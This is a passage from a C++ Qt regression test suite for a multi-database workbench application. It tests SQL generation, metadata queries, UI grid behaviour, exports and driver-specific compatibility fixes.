            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        QVERIFY(pgUpsert.contains(QStringLiteral("ON CONFLICT (\"id\") DO UPDATE SET")));
        QVERIFY(pgUpsert.contains(QStringLiteral("\"name\" = EXCLUDED.\"name\"")));

        const QString sqlitePkOnly = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLite, QStringLiteral("main"), QStringLiteral("tags"),
            pkCols, {{QStringLiteral("42")}}, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        QVERIFY(sqlitePkOnly.contains(QStringLiteral("ON CONFLICT (\"id\") DO NOTHING")));

        const QString missingPk = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            cols, rows, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, {});
        QVERIFY(missingPk.contains(QStringLiteral("未检测到已映射的主键列")));

        QTemporaryDir sqliteDir;
        QVERIFY(sqliteDir.isValid());
        quesail::ConnectionProfile sqliteProfile;
        sqliteProfile.driver = quesail::DatabaseKind::SQLite;
        sqliteProfile.database = sqliteDir.filePath(QStringLiteral("upsert.sqlite"));
        {
            QFile initFile(sqliteProfile.database);
            QVERIFY(initFile.open(QIODevice::WriteOnly));
            initFile.close();
        }
        auto db = quesail::connectDatabase(sqliteProfile);
        const auto cancel = quesail::cancellation();
        QVERIFY(db->execute(QStringLiteral("CREATE TABLE \"users\" (\"id\" INTEGER PRIMARY KEY, \"name\" TEXT, \"email\" TEXT)"),
                            {1, 1024 * 1024, 65536}, cancel).error.isEmpty());
        QVERIFY(db->execute(QStringLiteral("INSERT INTO \"users\" (\"id\", \"name\", \"email\") VALUES (1, 'Old', 'old@example.com')"),
                            {1, 1024 * 1024, 65536}, cancel).error.isEmpty());
        const QString liveUpsert = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLite, QString{}, QStringLiteral("users"),
            cols, {{QStringLiteral("1"), QStringLiteral("NewAlice"), QStringLiteral("new@example.com")},
                   {QStringLiteral("2"), QStringLiteral("Bob"), QStringLiteral("bob@example.com")}},
            true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        for (const QString &stmt : liveUpsert.split(QLatin1Char('\n'), Qt::SkipEmptyParts)) {
            const auto r = db->execute(stmt, {1, 1024 * 1024, 65536}, cancel);
            QVERIFY2(r.error.isEmpty(), qPrintable(r.error));
        }
        const auto checkRes = db->execute(QStringLiteral("SELECT \"id\", \"name\", \"email\" FROM \"users\" ORDER BY \"id\""),
                                          {10, 1024 * 1024, 65536}, cancel);
        QVERIFY2(checkRes.error.isEmpty(), qPrintable(checkRes.error));
        QCOMPARE(checkRes.rows.size(), 2);
        QCOMPARE(checkRes.rows.at(0).at(1).toString(), QStringLiteral("NewAlice"));
        QCOMPARE(checkRes.rows.at(1).at(1).toString(), QStringLiteral("Bob"));
    }

    // R4 (#11114): EstimatedPlan SVG, HTML, and PNG exports
    {
        quesail::EstimatedPlan plan;
        plan.driver = quesail::DatabaseKind::PostgreSQL;
        plan.format = QStringLiteral("postgres-json");
        plan.complete = true;
        quesail::EstimatedPlanNode root;
        root.operation = QStringLiteral("Hash Join");
        root.rows = 120.0;
        root.totalCost = 42.5;
        root.children = {1};
        quesail::EstimatedPlanNode scan;
        scan.operation = QStringLiteral("Index Scan");
        scan.object = QStringLiteral("orders");
        scan.index = QStringLiteral("idx_orders_user");
        scan.rows = 12.0;
        scan.totalCost = 8.4;
        plan.nodes = {root, scan};
        plan.roots = {0};

        const QByteArray svg = quesail::estimatedPlanSvg(plan);
        QVERIFY(svg.contains("<svg "));
        QVERIFY(svg.contains("Hash Join"));
        QVERIFY(svg.contains("Index Scan"));

        const QByteArray html = quesail::estimatedPlanHtml(plan);
        QVERIFY(html.contains("<!DOCTYPE html>"));
        QVERIFY(html.contains("<svg "));
        QVERIFY(html.contains("idx_orders_user"));

        const QByteArray png = EstimatedPlanView::renderPlanPng(plan);
        QVERIFY(png.startsWith(QByteArray::fromHex("89504e470d0a1a0a")));
    }

    // R5 (#15856): OceanBase Oracle / Oracle partition metadata query + TablePane partition tab
    {
        const QString sql = quesail::oceanBaseOraclePartitionMetadataSql(
            QStringLiteral("'SYSDBA'"), QStringLiteral("'ORDERS_PART'"));
        QVERIFY(sql.contains(QStringLiteral("ALL_TAB_PARTITIONS")));
        QVERIFY(sql.contains(QStringLiteral("ALL_PART_TABLES")));
        QVERIFY(sql.contains(QStringLiteral("PARTITIONING_TYPE")));
        QVERIFY(sql.contains(QStringLiteral("SUBPARTITIONING_TYPE")));
        QVERIFY(sql.contains(QStringLiteral("HIGH_VALUE")));

        quesail::ConnectionProfile obProfile;
        obProfile.id = QStringLiteral("ob-oracle-1");
        obProfile.driver = quesail::DatabaseKind::OceanBaseOracle;
        quesail::CatalogNode tblNode;
        tblNode.kind = QStringLiteral("table");
        tblNode.schema = QStringLiteral("SALES");
        tblNode.object = QStringLiteral("ORDERS_PART");
        TablePane pane(obProfile, tblNode, true);
        auto *partPage = pane.findChild<QWidget *>(QStringLiteral("tablePartitionsPage"));
        auto *sections = pane.findChild<QTabWidget *>(QStringLiteral("tableDesignSections"));
        QVERIFY(partPage);
        QVERIFY(sections);

        quesail::TableDefinition def;
        def.node = tblNode;
        def.exists = true;
        def.detailsLoaded = true;
        def.columns = {quesail::TableColumn{QStringLiteral("ID"), QStringLiteral("ID"), QStringLiteral("NUMBER(18)")}};
        def.partitions = {
            {QStringLiteral("P2025"), QStringLiteral("RANGE"), QStringLiteral("NONE"), QStringLiteral("2026-01-01"), QStringLiteral("USERS"), 1024, 1},
            {QStringLiteral("P2026"), QStringLiteral("RANGE"), QStringLiteral("NONE"), QStringLiteral("MAXVALUE"), QStringLiteral("USERS"), 256, 2}
        };
        pane.acceptDefinition(def);
        const int partTabIdx = sections->indexOf(partPage);
        QVERIFY(partTabIdx >= 0);
        QVERIFY(sections->isTabVisible(partTabIdx));
        auto *partGrid = pane.findChild<QTableView *>(QStringLiteral("tablePartitionsGrid"));
        QVERIFY(partGrid);
        QVERIFY(partGrid->model());
        QCOMPARE(partGrid->model()->rowCount(), 2);
        QCOMPARE(partGrid->model()->data(partGrid->model()->index(0, 0)).toString(), QStringLiteral("P2025"));

        def.partitions.clear();
        pane.acceptDefinition(def);
        QVERIFY(!sections->isTabVisible(partTabIdx));
    }

    // R6 (#9232): OpenAI Responses API emits prompt_cache_key when provided
    {
        quesail::AiModelRequest req;
        req.api = quesail::AiApi::OpenAiResponses;
        req.model = QStringLiteral("gpt-5");
        req.stream = true;
        const QJsonArray msgs{QJsonObject{{QStringLiteral("role"), QStringLiteral("user")},
                                          {QStringLiteral("content"), QStringLiteral("hi")}}};

        const QJsonObject withoutKey = quesail::aiProviderBody(req, msgs, {});
        QVERIFY(!withoutKey.contains(QStringLiteral("prompt_cache_key")));

        req.promptCacheKey = QStringLiteral("quesail-session-abc123");
        const QJsonObject withKey = quesail::aiProviderBody(req, msgs, {});
        QCOMPARE(withKey.value(QStringLiteral("prompt_cache_key")).toString(),
                 QStringLiteral("quesail-session-abc123"));
    }
}

void WorkbenchRegressionTest::testSprintRBugFixesAndRegressions() {
    // R7 (#15897): Suppress auto-completion after single letter + space
    {
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("a "), 2));
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("SELECT * FROM users t "), 22));
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("  "), 2));
        QVERIFY(SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("SELECT "), 7));
        QVERIFY(SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("t1 "), 3));
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral("a"), QStringLiteral("SELECT a"), 8));
    }

    // R8 (#16074): PgBouncer logical database alias preserved over backend reported physical DB
    {
        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::PostgreSQL;
        p.database = QStringLiteral("current");
        QCOMPARE(quesail::effectivePostgresDatabaseName(p, QStringLiteral("prod_shard_01")),
                 QStringLiteral("current"));

        quesail::ConnectionProfile unconfigured;
        unconfigured.driver = quesail::DatabaseKind::PostgreSQL;
        QCOMPARE(quesail::effectivePostgresDatabaseName(unconfigured, QStringLiteral("postgres")),
                 QStringLiteral("postgres"));

        quesail::CatalogNode conn;
        conn.kind = QStringLiteral("connection");
        quesail::CatalogNode realDb = conn;
        realDb.kind = QStringLiteral("database");
        realDb.name = realDb.database = QStringLiteral("prod_shard_01");
        QVector<quesail::CatalogNode> listed{realDb};
        quesail::ensureConfiguredPostgresDatabaseListed(p, conn, listed);
        QCOMPARE(listed.size(), 2);
        QCOMPARE(listed.first().name, QStringLiteral("current"));
        QCOMPARE(listed.first().database, QStringLiteral("current"));

        quesail::ensureConfiguredPostgresDatabaseListed(p, conn, listed);
        QCOMPARE(listed.size(), 2);
    }

    // R9 (#16503): Kafka broker endpoint formatting for consumer group lag Leader IP display
    {
        QCOMPARE(quesail::formatKafkaBrokerEndpoint(QStringLiteral("10.0.12.8"), 9092, 1),
                 QStringLiteral("10.0.12.8:9092"));
        QCOMPARE(quesail::formatKafkaBrokerEndpoint(QStringLiteral("kafka-01.internal"), 0, 2),
                 QStringLiteral("kafka-01.internal"));
        QCOMPARE(quesail::formatKafkaBrokerEndpoint({}, -1, 3),
                 QStringLiteral("broker#3"));
        QCOMPARE(quesail::formatKafkaBrokerEndpoint({}, -1, -1), QString{});
    }

    // R10 (#16107): Persist MQTT subscribed topics per connection
    {
        const QString profileId = QStringLiteral("test-sprint-r-mqtt-") +
            QUuid::createUuid().toString(QUuid::Id128);
        const auto cleanup = qScopeGuard([&] {
            quesail::saveMqttTopics(profileId, {});
        });

        QVERIFY(quesail::loadSavedMqttTopics(profileId).isEmpty());
        QVERIFY(quesail::addSavedMqttTopic(profileId, QStringLiteral("sensors/+/temp")));
        QVERIFY(quesail::addSavedMqttTopic(profileId, QStringLiteral("alerts/#")));
        QVERIFY(quesail::addSavedMqttTopic(profileId, QStringLiteral("sensors/+/temp")));
        QVERIFY(!quesail::addSavedMqttTopic(profileId, QStringLiteral("$share/group/topic")));
        QVERIFY(!quesail::addSavedMqttTopic(profileId, QStringLiteral("bad/#/level")));

        const QStringList loaded = quesail::loadSavedMqttTopics(profileId);
        QCOMPARE(loaded, (QStringList{QStringLiteral("sensors/+/temp"), QStringLiteral("alerts/#")}));

        QVERIFY(quesail::removeSavedMqttTopic(profileId, QStringLiteral("sensors/+/temp")));
        QCOMPARE(quesail::loadSavedMqttTopics(profileId), (QStringList{QStringLiteral("alerts/#")}));
    }

    // R11 (#15819): Grid column drag reorder is NOT auto-saved; explicit save/reset works
    {
        const QString tableKey = QStringLiteral("test-sprint-r-grid-") +
            QUuid::createUuid().toString(QUuid::Id128);
        const auto cleanup = qScopeGuard([&] {
            QSettings s;
            s.remove(QStringLiteral("grid/columnOrder/") + tableKey);
        });

        QTableView grid;
        QStandardItemModel model(1, 3);
        model.setHorizontalHeaderLabels({QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("created_at")});
        grid.setModel(&model);
        grid.horizontalHeader()->setSectionsMovable(true);

        // Simulate user dragging "created_at" (logical 2) to visual position 0 without saving
        grid.horizontalHeader()->moveSection(grid.horizontalHeader()->visualIndex(2), 0);
        QCOMPARE(quesail::ui::currentGridColumnOrder(grid),
                 (QStringList{QStringLiteral("created_at"), QStringLiteral("id"), QStringLiteral("name")}));
        QVERIFY(quesail::ui::loadSavedGridColumnOrder(tableKey).isEmpty());

        // Reopening on another grid should keep default logical order until explicitly saved
        QTableView freshGrid;
        freshGrid.setModel(&model);
        freshGrid.horizontalHeader()->setSectionsMovable(true);
        QVERIFY(!quesail::ui::applySavedGridColumnOrder(freshGrid, tableKey));
        QCOMPARE(quesail::ui::currentGridColumnOrder(freshGrid),
                 (QStringList{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("created_at")}));

        // Explicit save + reopen restores custom order; reset clears storage and restores logical order
        quesail::ui::saveGridColumnOrder(grid, tableKey);
        QCOMPARE(quesail::ui::loadSavedGridColumnOrder(tableKey),
                 (QStringList{QStringLiteral("created_at"), QStringLiteral("id"), QStringLiteral("name")}));
        QVERIFY(quesail::ui::applySavedGridColumnOrder(freshGrid, tableKey));
        QCOMPARE(quesail::ui::currentGridColumnOrder(freshGrid),
                 (QStringList{QStringLiteral("created_at"), QStringLiteral("id"), QStringLiteral("name")}));

        quesail::ui::resetGridColumnOrder(freshGrid, tableKey);
        QVERIFY(quesail::ui::loadSavedGridColumnOrder(tableKey).isEmpty());
        QCOMPARE(quesail::ui::currentGridColumnOrder(freshGrid),
                 (QStringList{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("created_at")}));
    }

    // R12 (#16291): ShenTong (Oscar) schema, tables folder, and table import support
    {
        QVERIFY(quesail::supportsTableAction(quesail::DatabaseKind::Oscar, quesail::TableAction::ImportCsv));

        const auto schemaActions = quesail::nodeActions(
            QStringLiteral("schema"), true, quesail::DatabaseKind::Oscar);
        QVERIFY(schemaActions.contains(quesail::NodeAction::ImportTable));
        QVERIFY(schemaActions.contains(quesail::NodeAction::RunDatabaseSqlFile));

        const auto tablesActions = quesail::nodeActions(
            QStringLiteral("tables"), true, quesail::DatabaseKind::Oscar);
        QVERIFY(tablesActions.contains(quesail::NodeAction::ImportTable));

        const auto tableActions = quesail::nodeActions(
            QStringLiteral("table"), true, quesail::DatabaseKind::Oscar);
        QVERIFY(tableActions.contains(quesail::NodeAction::ImportTable));

        quesail::CatalogNode sysSchema;
        sysSchema.kind = QStringLiteral("schema");
        sysSchema.schema = QStringLiteral("SYS_CATALOG");
        const auto sysActions = quesail::scopedNodeActions(
            sysSchema, true, quesail::DatabaseKind::Oscar);
        QVERIFY(!sysActions.contains(quesail::NodeAction::ImportTable));
    }
}

void WorkbenchRegressionTest::testSprintSFeatures() {
    // S1 (#16438): Cell-level and multi-cell undo for uncommitted DataGridModel edits
    {
        DataGridModel model;
        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id");
        c1.primaryKey = 1;
        c2.name = QStringLiteral("name");
        c3.name = QStringLiteral("note");
        model.schema.columns = {c1, c2, c3};
        model.editable = true;

        quesail::DataRowChange row1;
        row1.original = row1.values = {1, QStringLiteral("Alice"), QStringLiteral("v1")};
        quesail::DataRowChange row2;
        row2.original = row2.values = {2, QStringLiteral("Bob"), QStringLiteral("v2")};
        model.rows = {row1, row2};

        QVERIFY(!model.isCellModified(model.index(0, 1)));
        QVERIFY(model.setData(model.index(0, 1), QStringLiteral("Alice_Edited")));
        QVERIFY(model.setData(model.index(0, 2), QStringLiteral("v1_edited")));
        QVERIFY(model.setData(model.index(1, 2), QStringLiteral("v2_edited")));
        QVERIFY(model.isCellModified(model.index(0, 1)));
        QVERIFY(model.isCellModified(model.index(0, 2)));
        QCOMPARE(model.pendingCount(), 2);

        // Reverting one cell keeps sibling modified cell in the same row intact
        model.restoreCell(model.index(0, 1));
        QCOMPARE(model.data(model.index(0, 1), Qt::EditRole).toString(), QStringLiteral("Alice"));
        QVERIFY(!model.isCellModified(model.index(0, 1)));
        QVERIFY(model.isCellModified(model.index(0, 2)));
        QCOMPARE(model.rows.at(0).state, quesail::DataRowState::Modified);

        // Batch revert remaining modified cells across rows
        const int reverted = model.restoreCells({model.index(0, 1), model.index(0, 2), model.index(1, 2)});
        QCOMPARE(reverted, 2);
        QCOMPARE(model.rows.at(0).state, quesail::DataRowState::Clean);
        QCOMPARE(model.rows.at(1).state, quesail::DataRowState::Clean);
        QCOMPARE(model.pendingCount(), 0);
    }

    // S2 (#15694): Persistent DataPane filter history (MRU, dedup, clear)
    {
        const QString key = QStringLiteral("test-sprint-s-filter-") +
            QUuid::createUuid().toString(QUuid::Id128);
        const auto cleanup = qScopeGuard([&] { DataPane::clearFilterHistory(key); });

        QVERIFY(DataPane::loadFilterHistory(key).isEmpty());
        DataPane::recordFilterHistory(key, {QStringLiteral("status"), quesail::DataFilter::Equal, QStringLiteral("active")});
        DataPane::recordFilterHistory(key, {QStringLiteral("email"), quesail::DataFilter::Contains, QStringLiteral("@example.com")});
        DataPane::recordFilterHistory(key, {QStringLiteral("status"), quesail::DataFilter::Equal, QStringLiteral("active")});
        DataPane::recordFilterHistory(key, {QString{}, quesail::DataFilter::Equal, QStringLiteral("ignored")});

        const auto loaded = DataPane::loadFilterHistory(key);
        QCOMPARE(loaded.size(), 2);
        QCOMPARE(loaded.at(0).column, QStringLiteral("status"));
        QCOMPARE(loaded.at(0).value, QStringLiteral("active"));
        QCOMPARE(loaded.at(1).column, QStringLiteral("email"));

        DataPane::clearFilterHistory(key);
        QVERIFY(DataPane::loadFilterHistory(key).isEmpty());
    }

    // S3 (#14726): Schema Compare unchecks destructive OnlyInTarget objects by default
    {
        QVERIFY(SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::OnlyInSource));
        QVERIFY(SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::Modified));
        QVERIFY(!SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::OnlyInTarget));
        QVERIFY(!SchemaComparePane::defaultCheckedForDiff(quesail::SchemaDiffKind::Identical));
    }

    // S4 (#16579): MySQL / TDSQL / OceanBase MySQL partition metadata SQL & TablePane tab visibility
    {
        const QString sql = quesail::mysqlPartitionMetadataSql(QStringLiteral("'sales'"), QStringLiteral("'orders'"));
        QVERIFY(sql.contains(QStringLiteral("information_schema.PARTITIONS")));
        QVERIFY(sql.contains(QStringLiteral("PARTITION_METHOD")));
        QVERIFY(sql.contains(QStringLiteral("PARTITION_DESCRIPTION")));
        QVERIFY(sql.contains(QStringLiteral("PARTITION_NAME IS NOT NULL")));

        quesail::ConnectionProfile tdsqlProfile;
        tdsqlProfile.id = QStringLiteral("tdsql-1");
        tdsqlProfile.driver = quesail::DatabaseKind::TdSql;
        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.database = QStringLiteral("sales");
        node.object = QStringLiteral("orders");
        TablePane pane(tdsqlProfile, node, true);
        auto *partPage = pane.findChild<QWidget *>(QStringLiteral("tablePartitionsPage"));
        auto *sections = pane.findChild<QTabWidget *>(QStringLiteral("tableDesignSections"));
        QVERIFY(partPage);
        QVERIFY(sections);

        quesail::TableDefinition def;
        def.node = node;
        def.exists = true;
        def.detailsLoaded = true;
        def.columns = {quesail::TableColumn{QStringLiteral("id"), QStringLiteral("id"), QStringLiteral("bigint")}};
        def.partitions = {
            {QStringLiteral("p0"), QStringLiteral("HASH"), QStringLiteral("NONE"), QString{}, QString{}, 500, 1},
            {QStringLiteral("p1"), QStringLiteral("HASH"), QStringLiteral("NONE"), QString{}, QString{}, 510, 2}
        };
        pane.acceptDefinition(def);
        QVERIFY(sections->isTabVisible(sections->indexOf(partPage)));
    }

    // S5 (#6752): Nacos configuration rename mutation & plan generation
    {
        QVERIFY(quesail::isNacosMutation(QStringLiteral("renameConfig")));
        quesail::ConnectionProfile nacos;
        nacos.driver = quesail::DatabaseKind::Nacos;
        nacos.database = QStringLiteral("public");

        const auto req = quesail::nacosRequest(nacos, QJsonObject{
            {QStringLiteral("operation"), QStringLiteral("renameConfig")},
            {QStringLiteral("namespaceId"), QStringLiteral("dev")},
            {QStringLiteral("groupName"), QStringLiteral("DEFAULT_GROUP")},
            {QStringLiteral("dataId"), QStringLiteral("old.yaml")},
            {QStringLiteral("newDataId"), QStringLiteral("new.yaml")},
            {QStringLiteral("expectedMd5"), QStringLiteral("0123456789abcdef0123456789abcdef")},
            {QStringLiteral("expectedId"), QStringLiteral("101")},
            {QStringLiteral("expectedModified"), QStringLiteral("1700000000000")}
        });
        QCOMPARE(req.operation, QStringLiteral("renameConfig"));
        QCOMPARE(req.targetGroup, QStringLiteral("DEFAULT_GROUP"));
        QCOMPARE(req.targetDataId, QStringLiteral("new.yaml"));
        QVERIFY(req.writes);

        QVERIFY_THROWS_EXCEPTION(std::exception, quesail::nacosRequest(nacos, QJsonObject{
            {QStringLiteral("operation"), QStringLiteral("renameConfig")},
            {QStringLiteral("groupName"), QStringLiteral("DEFAULT_GROUP")},
            {QStringLiteral("dataId"), QStringLiteral("same.yaml")},
            {QStringLiteral("newDataId"), QStringLiteral("same.yaml")},
            {QStringLiteral("expectedMd5"), QStringLiteral("0123456789abcdef0123456789abcdef")},
            {QStringLiteral("expectedId"), QStringLiteral("101")},
            {QStringLiteral("expectedModified"), QStringLiteral("1700000000000")}
        }));

        const auto plan = quesail::buildNacosRenamePlan(QJsonObject{
            {QStringLiteral("namespaceId"), QStringLiteral("dev")},
            {QStringLiteral("groupName"), QStringLiteral("DEFAULT_GROUP")},
            {QStringLiteral("dataId"), QStringLiteral("old.yaml")},
            {QStringLiteral("content"), QStringLiteral("key: value\n")},
            {QStringLiteral("type"), QStringLiteral("yaml")},
            {QStringLiteral("desc"), QStringLiteral("service cfg")},
            {QStringLiteral("expectedMd5"), QStringLiteral("0123456789abcdef0123456789abcdef")},
            {QStringLiteral("expectedId"), QStringLiteral("101")},
            {QStringLiteral("expectedModified"), QStringLiteral("1700000000000")}
        }, QStringLiteral("APP_GROUP"), QStringLiteral("new.yaml"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("operation")).toString(), QStringLiteral("createConfig"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("groupName")).toString(), QStringLiteral("APP_GROUP"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("dataId")).toString(), QStringLiteral("new.yaml"));
        QCOMPARE(plan.createCommand.value(QStringLiteral("content")).toString(), QStringLiteral("key: value\n"));
        QCOMPARE(plan.deleteCommand.value(QStringLiteral("operation")).toString(), QStringLiteral("deleteConfig"));
        QCOMPARE(plan.deleteCommand.value(QStringLiteral("confirm")).toString(), QStringLiteral("old.yaml"));
    }

    // S6 (#16183): Multi-table batch Excel workbook export with unique sanitized sheet names
    {
        QSet<QString> used;
        const QString s1 = quesail::sanitizeXlsxSheetName(QStringLiteral("orders/2026:main"), used);
        const QString s2 = quesail::sanitizeXlsxSheetName(QStringLiteral("orders/2026:main"), used);
        const QString sLong = quesail::sanitizeXlsxSheetName(QString(40, QLatin1Char('A')), used);
        QCOMPARE(s1, QStringLiteral("orders_2026_main"));
        QCOMPARE(s2, QStringLiteral("orders_2026_main_2"));
        QVERIFY(sLong.size() <= 31);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString outPath = dir.filePath(QStringLiteral("batch_tables.xlsx"));
        quesail::QueryResult usersRes;
        usersRes.columns = {QStringLiteral("id"), QStringLiteral("name")};
        usersRes.rows = {{1, QStringLiteral("Alice")}};
        quesail::QueryResult ordersRes;
        ordersRes.columns = {QStringLiteral("order_id"), QStringLiteral("amount")};
        ordersRes.rows = {{1001, 88}};

        quesail::exportMultiTableXlsxFile(
            outPath,
            {
                {QStringLiteral("users"), usersRes, {}},
                {QStringLiteral("orders"), ordersRes, {}}
            },
            quesail::TaskContext{quesail::cancellation(), {}});

        const QStringList sheets = quesail::readXlsxSheetNames(outPath);
        QCOMPARE(sheets, (QStringList{QStringLiteral("users"), QStringLiteral("orders")}));
        const auto p1 = quesail::readXlsxPreview(outPath, 1);
        QCOMPARE(p1.columns, (QStringList{QStringLiteral("order_id"), QStringLiteral("amount")}));
        QCOMPARE(p1.rows.size(), 1);
        QCOMPARE(p1.rows.at(0).at(0).toString(), QStringLiteral("1001"));
    }
}

void WorkbenchRegressionTest::testSprintSBugFixesAndRegressions() {
    // S7 (#16298): Oracle 10g compatibility avoids ALL_ARGUMENTS.DEFAULTED when includeDefaulted=false
    {
        const QString sql11 = quesail::oracleRoutineMetadataSql(QStringLiteral("'HR'"), false, true);
        const QString sql10 = quesail::oracleRoutineMetadataSql(QStringLiteral("'HR'"), false, false);
        QVERIFY(sql11.contains(QStringLiteral("a.defaulted")));
        QVERIFY(!sql10.contains(QStringLiteral("defaulted"), Qt::CaseInsensitive));

        const QString pSql11 = quesail::oracleParameterMetadataSql(QStringLiteral("'HR'"), false, true, true);
        const QString pSql10 = quesail::oracleParameterMetadataSql(QStringLiteral("'HR'"), false, true, false);
        QVERIFY(pSql11.contains(QStringLiteral("a.defaulted")));
        QVERIFY(!pSql10.contains(QStringLiteral("defaulted"), Qt::CaseInsensitive));

        const QString cat11 = quesail::oracleCatalogParametersSql(QStringLiteral("'HR'"), QStringLiteral("'CALC'"), true);
        const QString cat10 = quesail::oracleCatalogParametersSql(QStringLiteral("'HR'"), QStringLiteral("'CALC'"), false);
        QVERIFY(cat11.contains(QStringLiteral("defaulted")));
        QVERIFY(!cat10.contains(QStringLiteral("defaulted")));
    }

    // S8 (#15829): MariaDB DEFAULT NULL never emitted as DEFAULT 'NULL' on comment edits or schema compare
    {
        QString reason;
        QCOMPARE(quesail::normalizeMariaDbColumnDefault(QStringLiteral("NULL"), false, reason),
                 QStringLiteral("NULL"));
        QCOMPARE(quesail::normalizeMariaDbColumnDefault(QStringLiteral("'NULL'"), false, reason),
                 QStringLiteral("'NULL'"));
        QVERIFY(reason.isEmpty());

        quesail::ConnectionProfile maria;
        maria.driver = quesail::DatabaseKind::MariaDB;
        quesail::TableDefinition before, after;
        before.exists = after.exists = true;
        before.node.kind = after.node.kind = QStringLiteral("table");
        before.node.database = after.node.database = QStringLiteral("app");
        before.node.object = after.node.object = QStringLiteral("t1");
        quesail::TableColumn col;
        col.originalName = col.name = QStringLiteral("note");
        col.type = QStringLiteral("varchar(100)");
        col.nullable = true;
        col.defaultExpression = QStringLiteral("NULL");
        before.columns = {col};
        col.comment = QStringLiteral("备注更新");
        after.columns = {col};

        const QStringList stmts = quesail::tableChangeSql(maria, before, after);
        const QString combined = stmts.join(QLatin1Char('\n'));
        QVERIFY(!combined.contains(QStringLiteral("DEFAULT 'NULL'")));
        QVERIFY(combined.contains(QStringLiteral("DEFAULT NULL")));

        quesail::TableColumn emptyNullable = col;
        emptyNullable.defaultExpression.clear();
        emptyNullable.comment.clear();
        col.comment.clear();
        quesail::er::Project srcProj, dstProj;
        srcProj.driver = dstProj.driver = quesail::DatabaseKind::MariaDB;
        srcProj.database = dstProj.database = QStringLiteral("app");
        before.columns = {col};
        after.columns = {emptyNullable};
        srcProj.add(before, true);
        dstProj.add(after, true);
        const auto diff = quesail::compareSchemaProjects(srcProj, dstProj);
        QCOMPARE(diff.modifiedCount, 0);
        QCOMPARE(diff.identicalCount, 1);
    }

    // S9 (#16510): MySQL ERROR 1820 / 1862 expired password detection & password change SQL
    {
        QVERIFY(quesail::isMySqlExpiredPasswordError(1820, QStringLiteral("You must reset your password using ALTER USER statement")));
        QVERIFY(quesail::isMySqlExpiredPasswordError(1862, QStringLiteral("Your password has expired")));
        QVERIFY(quesail::isMySqlExpiredPasswordError(0, QStringLiteral("ERROR 1820 (HY000): must reset your password")));
        QVERIFY(!quesail::isMySqlExpiredPasswordError(1045, QStringLiteral("Access denied for user")));

        QCOMPARE(quesail::mysqlChangeExpiredPasswordSql(QStringLiteral("New'Pass\\1")),
                 QStringLiteral("ALTER USER USER() IDENTIFIED BY 'New''Pass\\\\1'"));
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::mysqlChangeExpiredPasswordSql(QString{}));
    }

    // S10 (#15934): Oracle routine INVALID compile status badge detail
    {
        QCOMPARE(quesail::formatOracleObjectStatusDetail(QStringLiteral("PROCEDURE"), QStringLiteral("INVALID")),
                 QStringLiteral("INVALID · PROCEDURE"));
        QCOMPARE(quesail::formatOracleObjectStatusDetail(QStringLiteral("FUNCTION"), QStringLiteral("VALID")),
                 QStringLiteral("FUNCTION"));
        QCOMPARE(quesail::formatOracleObjectStatusDetail({}, QStringLiteral("invalid")),
                 QStringLiteral("INVALID"));
    }

    // S11 (#16230): SQL Server routine/view save line-ending normalization
    {
        const QString mixed = QStringLiteral("CREATE PROC dbo.p1\nAS\r\nBEGIN\r  SELECT 1;\nEND\n");
        const QString normalized = quesail::normalizeSqlServerSourceLineEndings(mixed);
        QCOMPARE(normalized, QStringLiteral("CREATE PROC dbo.p1\r\nAS\r\nBEGIN\r\n  SELECT 1;\r\nEND\r\n"));
        QVERIFY(quesail::sqlSourceEquivalentIgnoringLineEndings(
            QStringLiteral("CREATE VIEW dbo.v1 AS\nSELECT 1;"),
            QStringLiteral("CREATE VIEW dbo.v1 AS\r\nSELECT 1;")));
    }

    // S12 (#16696): PostgreSQL logical SQL dump covers sequences and full schema objects
    {
        const QString seqDdl = quesail::buildPostgresSequenceDdl(
            QStringLiteral("public"), QStringLiteral("order_seq"), 100, 2, 1, 99999, 10, true);
        QCOMPARE(seqDdl,
                 QStringLiteral("CREATE SEQUENCE IF NOT EXISTS \"public\".\"order_seq\" "
                                "INCREMENT BY 2 MINVALUE 1 MAXVALUE 99999 START WITH 100 CACHE 10 CYCLE;"));

        quesail::CatalogNode schemaNode;
        schemaNode.kind = QStringLiteral("schema");
        schemaNode.database = QStringLiteral("appdb");
        schemaNode.schema = QStringLiteral("public");
        const QStringList args = quesail::pgwireDumpArguments(quesail::DatabaseKind::PostgreSQL, schemaNode, false);
        QVERIFY(args.contains(QStringLiteral("--schema")));
        QVERIFY(args.contains(QStringLiteral("--schema-only")));
        QVERIFY(!args.contains(QStringLiteral("--table")));
    }
}

void WorkbenchRegressionTest::testSprintTFeatures() {
